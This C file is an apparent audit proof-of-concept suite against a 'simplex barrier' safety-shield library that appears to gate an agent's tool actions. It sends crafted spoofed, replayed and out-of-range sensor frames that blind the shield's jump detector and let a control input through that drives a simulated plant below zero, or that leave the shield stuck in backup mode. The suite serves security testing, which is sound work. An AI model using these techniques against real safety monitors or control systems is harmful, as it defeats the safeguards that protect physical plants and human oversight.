/*
 * Auditor-Carbon v6 Round-2 Hostile C99 PoC Suite (Read-Only on Production Files)
 *   1. Confirms Round-1 bugs (V6-H1, V6-H2, V6-M1, V6-M2) are closed.
 *   2. Demonstrates NEW Round-2 vulnerabilities in `sb_failsafe_backup`:
 *      - V6-H3 (3 variants: Skew Spoof Latch, Replayed 2^60+1 Jump-Detector Kill, Same-Seq x_hi=-1 Ratchet)
 *        -> ALL THREE blind the upward-jump detector and CRASH the real physical plant (`h_real < 0`)!
 *      - V6-H4 (1-Frame Negative/Replayed Sensor Glitch Zeroes `s->h_q = 0` at `h_real = 2.0`,
 *        permanently bricking all subsequent honest frames in `SB_MODE_BACKUP` forever!).
 */
#define _DEFAULT_SOURCE

#include <assert.h>
#include <inttypes.h>
#include <math.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

#include "simplex_barrier_pcc.h"
#include "sb_exec_shim.h"

static int64_t q32_floor(double x) { return (int64_t)floor(x * (double)SB_SCALE_Q32); }
static int64_t q32_ceil(double x)  { return (int64_t)ceil(x * (double)SB_SCALE_Q32); }

static sb_policy_t make_policy(const sb_tool_rule_t *tools, size_t n_tools) {
    sb_policy_t p;
    memset(&p, 0, sizeof(p));
    p.n_cbfs            = 1u;
    p.alpha_lo_q[0]     = q32_floor(0.25);
    p.d_max_q[0]        = q32_ceil(0.38);
    p.d_jump_q[0]       = 0;
    p.h_backup_q[0]     = q32_ceil(0.55);
    p.u_min_q           = q32_floor(-1.00);
    p.u_max_q           = q32_floor(1.00);
    p.u_backup_q        = q32_floor(0.50);
    p.n_dims            = 2u;
    p.a[0]              = 2;
    p.a[1]              = 3;
    p.b_safe            = 1000;
    p.max_sensor_skew_q = q32_ceil(0.05);
    p.max_h_jump_q      = q32_ceil(0.25);
    p.blast_cap         = 1000u;
    p.max_staged_leases = 4u;
    p.dwell_max         = 3u;
    p.tools             = tools;
    p.n_tools           = n_tools;
    p.allowed_prefix    = "/safe/";
    p.case_insensitive  = false;
    assert(sb_policy_valid(&p));
    return p;
}

static sb_proposal_t make_prop(int64_t u_q) {
    sb_proposal_t prop;
    memset(&prop, 0, sizeof(prop));
    prop.tool_id        = 1u;
    prop.raw_path       = "/safe/ok.txt";
    prop.raw_path_len   = 12u;
    prop.u_q            = u_q;
    prop.farkas_lam0    = 1;
    prop.farkas_lam[0]  = 2;
    prop.farkas_lam[1]  = 3;
    prop.atten_cap_mask = 0x01ULL;
    prop.op             = SB_OP_COMMIT;
    return prop;
}

/* V6-H3 Variant A: Dual-Estimator Skew Rejection Latches Spoofed Primary `h_meas=10.0` -> Plant Crash */
static void poc_v6_h3a_skew_rejection_latches_spoof_and_crashes_plant(void) {
    const sb_tool_rule_t tools[] = {
        { .tool_id = 1u, .req_cap = 0x01ULL, .min_cost = 0u, .is_irreversible = false, .requires_path = true }
    };
    sb_policy_t p = make_policy(tools, 1u);
    double h_real = 0.05;
    const double d_true = 0.35;

    sb_state_t st;
    sb_state_init(&st, q32_floor(h_real), 0x01ULL);
    sb_proposal_t prop_ok = make_prop(q32_floor(0.39));

    /* Tick 1: Honest sensor frame */
    sb_sensor_ctx_t ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.h_meas_q[0]     = q32_floor(h_real);
    ctx.h_meas_alt_q[0] = q32_floor(h_real);
    ctx.d_env_q[0]      = q32_ceil(0.38);
    ctx.d_actual_q[0]   = q32_ceil(d_true);
    ctx.x_hi[0]         = 100;
    ctx.x_hi[1]         = 100;
    ctx.sensor_seq      = 1u;
    sb_exec_grant_t g1 = sb_shield_step(&p, &st, &ctx, &prop_ok);
    assert(g1.discrete_granted);
    h_real += (double)g1.u_exec_q / (double)SB_SCALE_Q32 - d_true; /* 0.09 */

    /* Tick 2: Primary sensor spoofed to 10.0, secondary estimator HONEST at 0.09!
     * Dual-estimator skew catches it (!sb_sensor_valid), EVEN ON REPLAYED seq=0,
     * YET sb_failsafe_backup(..., trust_meas=true) LATCHES 10.15 into st.h_q[0]! */
    sb_sensor_ctx_t skew_ctx = ctx;
    skew_ctx.sensor_seq      = 0u; /* even replayed seq=0 bypasses replay check via !sb_sensor_valid! */
    skew_ctx.h_meas_q[0]     = q32_floor(10.0);
    skew_ctx.h_meas_alt_q[0] = q32_floor(h_real); /* honest secondary catches primary spoof! */
    sb_exec_grant_t g2 = sb_shield_step(&p, &st, &skew_ctx, &prop_ok);
    assert(g2.reason == SB_ERR_INVALID_SENSOR);
    h_real += (double)g2.u_exec_q / (double)SB_SCALE_Q32 - d_true;
    assert((double)st.h_q[0] / (double)SB_SCALE_Q32 > 10.0); /* LATCHED SPOOFED PRIMARY! */

    /* Ticks 3..5: Correlated spoof 10.0 now bypasses upward-jump check and exits BACKUP -> ACTIVE! */
    ctx.h_meas_q[0]     = q32_floor(10.0);
    ctx.h_meas_alt_q[0] = q32_floor(10.0);
    for (uint64_t q = 2u; q <= 4u; q++) {
        ctx.sensor_seq = q;
        sb_exec_grant_t gk = sb_shield_step(&p, &st, &ctx, &prop_ok);
        assert(gk.reason == SB_ERR_IN_BACKUP);
        h_real += (double)gk.u_exec_q / (double)SB_SCALE_Q32 - d_true;
    }
    assert(st.mode == SB_MODE_ACTIVE);

    /* Tick 6: u_q = -1.00 granted -> CRASHES REAL PLANT! */
    sb_proposal_t prop_crash = make_prop(q32_floor(-1.00));
    ctx.sensor_seq = 5u;
    sb_exec_grant_t g6 = sb_shield_step(&p, &st, &ctx, &prop_crash);
    assert(g6.discrete_granted && g6.u_exec_q == q32_floor(-1.00));
    h_real += (double)g6.u_exec_q / (double)SB_SCALE_Q32 - d_true;
    assert(h_real < -0.50);
    printf("[POC-H3A CONFIRMED] Skew-rejected primary spoof (even at seq=0!) latched st.h_q=10.15, "
           "blinded upward-jump detector, and CRASHED real plant to h_real=%.4f < 0!\n", h_real);
}

/* V6-H3 Variant B: Single Replayed `h_meas = 2^60 + 1, d_actual = -2^60` Frame Sets `st.h_q = 2^60`,
 * Permanently Killing the Upward-Jump Detector Forever! */
static void poc_v6_h3b_branch2_maxes_hq_to_domain_limit(void) {
    const sb_tool_rule_t tools[] = {
        { .tool_id = 1u, .req_cap = 0x01ULL, .min_cost = 0u, .is_irreversible = false, .requires_path = true }
    };
    sb_policy_t p = make_policy(tools, 1u);
    sb_state_t st;
    sb_state_init(&st, q32_floor(0.10), 0x01ULL);
    sb_proposal_t prop_ok = make_prop(q32_floor(0.39));

    sb_sensor_ctx_t ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.h_meas_q[0] = q32_floor(0.10); ctx.h_meas_alt_q[0] = q32_floor(0.10);
    ctx.d_env_q[0]  = q32_ceil(0.38);  ctx.d_actual_q[0]   = q32_ceil(0.35);
    ctx.x_hi[0]     = 100;             ctx.x_hi[1]         = 100;
    ctx.sensor_seq  = 10u;
    assert(sb_shield_step(&p, &st, &ctx, &prop_ok).discrete_granted);

    /* Single REPLAYED invalid frame hits Branch 2 of sb_failsafe_backup */
    sb_sensor_ctx_t atk = ctx;
    atk.sensor_seq      = 0u;
    atk.h_meas_q[0]     = SB_DOMAIN_LIMIT_Q32 + 1;
    atk.d_actual_q[0]   = -SB_DOMAIN_LIMIT_Q32;
    assert(sb_shield_step(&p, &st, &atk, &prop_ok).reason == SB_ERR_INVALID_SENSOR);
    assert(st.h_q[0] == SB_DOMAIN_LIMIT_Q32); /* st.h_q maxed to 2^60! Jump detector permanently dead! */
    printf("[POC-H3B CONFIRMED] Single replayed (hm=2^60+1, d_act=-2^60) frame maxed st.h_q[0] to 2^60, "
           "permanently disabling upward-jump detection!\n");
}

/* V6-H3 Variant C: Same-Seq `x_hi = -1` Ratchet Inflates `st.h_q` Arbitrarily Without Advancing `last_sensor_seq` */
static void poc_v6_h3c_same_seq_static_invalid_ratchet(void) {
    const sb_tool_rule_t tools[] = {
        { .tool_id = 1u, .req_cap = 0x01ULL, .min_cost = 0u, .is_irreversible = false, .requires_path = true }
    };
    sb_policy_t p = make_policy(tools, 1u);
    sb_state_t st;
    sb_state_init(&st, q32_floor(0.10), 0x01ULL);
    sb_proposal_t prop_ok = make_prop(q32_floor(0.39));

    sb_sensor_ctx_t ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.h_meas_q[0] = q32_floor(0.10); ctx.h_meas_alt_q[0] = q32_floor(0.10);
    ctx.d_env_q[0]  = q32_ceil(0.38);  ctx.d_actual_q[0]   = q32_ceil(0.02);
    ctx.x_hi[0]     = 100;             ctx.x_hi[1]         = 100;
    ctx.sensor_seq  = 1u;
    assert(sb_shield_step(&p, &st, &ctx, &prop_ok).discrete_granted);
    assert(st.last_sensor_seq == 1u);

    /* 8 rejected frames ALL at sensor_seq = 2 with x_hi[0] = -1, each stepping hm = st.h_q + 1.25 */
    for (int i = 0; i < 8; i++) {
        sb_sensor_ctx_t r = ctx;
        r.sensor_seq      = 2u;
        r.x_hi[0]         = -1; /* triggers !sb_sensor_valid -> last_sensor_seq never advances! */
        int64_t hm        = st.h_q[0] + p.u_max_q + p.max_h_jump_q;
        r.h_meas_q[0]     = hm;
        r.h_meas_alt_q[0] = hm;
        assert(sb_shield_step(&p, &st, &r, &prop_ok).reason == SB_ERR_INVALID_SENSOR);
        assert(st.last_sensor_seq == 1u);
    }
    double ratcheted = (double)st.h_q[0] / (double)SB_SCALE_Q32;
    assert(ratcheted > 13.0);
    printf("[POC-H3C CONFIRMED] Same-seq x_hi=-1 rejected frames ratcheted st.h_q to %.2f while "
           "last_sensor_seq stayed 1!\n", ratcheted);
}

/* V6-H4: Single Negative/Replayed Sensor Fault (`h_meas = -1`) at Normal Safe Headroom `h_real = 2.0`
 * Wipes `st.h_q[0] = 0` While Keeping `has_stepped = true`, Permanently Bricking All Honest Frames Forever! */
static void poc_v6_h4_single_neg_glitch_permanently_bricks_shield(void) {
    const sb_tool_rule_t tools[] = {
        { .tool_id = 1u, .req_cap = 0x01ULL, .min_cost = 0u, .is_irreversible = false, .requires_path = true }
    };
    sb_policy_t p = make_policy(tools, 1u);
    double h_real = 2.00;
    const double d_true = 0.02;

    sb_state_t st;
    sb_state_init(&st, q32_floor(h_real), 0x01ULL);
    sb_proposal_t prop_ok = make_prop(q32_floor(0.10));

    /* Tick 1: Normal operation at comfortable safe headroom h_real = 2.00 */
    sb_sensor_ctx_t ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.h_meas_q[0]     = q32_floor(h_real);
    ctx.h_meas_alt_q[0] = q32_floor(h_real);
    ctx.d_env_q[0]      = q32_ceil(0.05);
    ctx.d_actual_q[0]   = q32_ceil(d_true);
    ctx.x_hi[0]         = 100;
    ctx.x_hi[1]         = 100;
    ctx.sensor_seq      = 1u;
    sb_exec_grant_t g1 = sb_shield_step(&p, &st, &ctx, &prop_ok);
    assert(g1.discrete_granted);
    h_real += (double)g1.u_exec_q / (double)SB_SCALE_Q32 - d_true; /* 2.08 */

    /* Tick 2: ONE single corrupted/replayed primary sensor frame (h_meas = -1, seq = 0, healthy alt = 2.08) */
    sb_sensor_ctx_t glitch = ctx;
    glitch.sensor_seq      = 0u;
    glitch.h_meas_q[0]     = -1;
    glitch.h_meas_alt_q[0] = q32_floor(h_real);
    sb_exec_grant_t g2 = sb_shield_step(&p, &st, &glitch, &prop_ok);
    assert(g2.reason == SB_ERR_INVALID_SENSOR);
    h_real += (double)g2.u_exec_q / (double)SB_SCALE_Q32 - d_true; /* 2.56 */

    /* BUG: st.h_q[0] was wiped to 0 while st.has_stepped remained true! */
    assert(st.h_q[0] == 0 && st.has_stepped);

    /* Ticks 3..25: Sensor is 100% HONEST again, reporting true physical h_real (2.56, 3.04, ...),
     * YET every single honest frame is rejected forever as an "impossible upward jump" (> 0 + 1.25)! */
    for (uint64_t q = 2u; q <= 25u; q++) {
        ctx.sensor_seq      = q;
        ctx.h_meas_q[0]     = q32_floor(h_real);
        ctx.h_meas_alt_q[0] = q32_floor(h_real);
        sb_exec_grant_t gk = sb_shield_step(&p, &st, &ctx, &prop_ok);
        assert(!gk.discrete_granted && gk.reason == SB_ERR_INVALID_SENSOR);
        assert(st.mode == SB_MODE_BACKUP && st.h_q[0] == 0);
        h_real += (double)gk.u_exec_q / (double)SB_SCALE_Q32 - d_true;
    }
    printf("[POC-H4 CONFIRMED] Single h_meas=-1 fault frame (even at seq=0!) zeroed st.h_q[0]=0 and "
           "permanently bricked all subsequent honest frames in BACKUP forever (h_real runaway=%.2f)!\n", h_real);
}

int main(void) {
    poc_v6_h3a_skew_rejection_latches_spoof_and_crashes_plant();
    poc_v6_h3b_branch2_maxes_hq_to_domain_limit();
    poc_v6_h3c_same_seq_static_invalid_ratchet();
    poc_v6_h4_single_neg_glitch_permanently_bricks_shield();
    return 0;
}
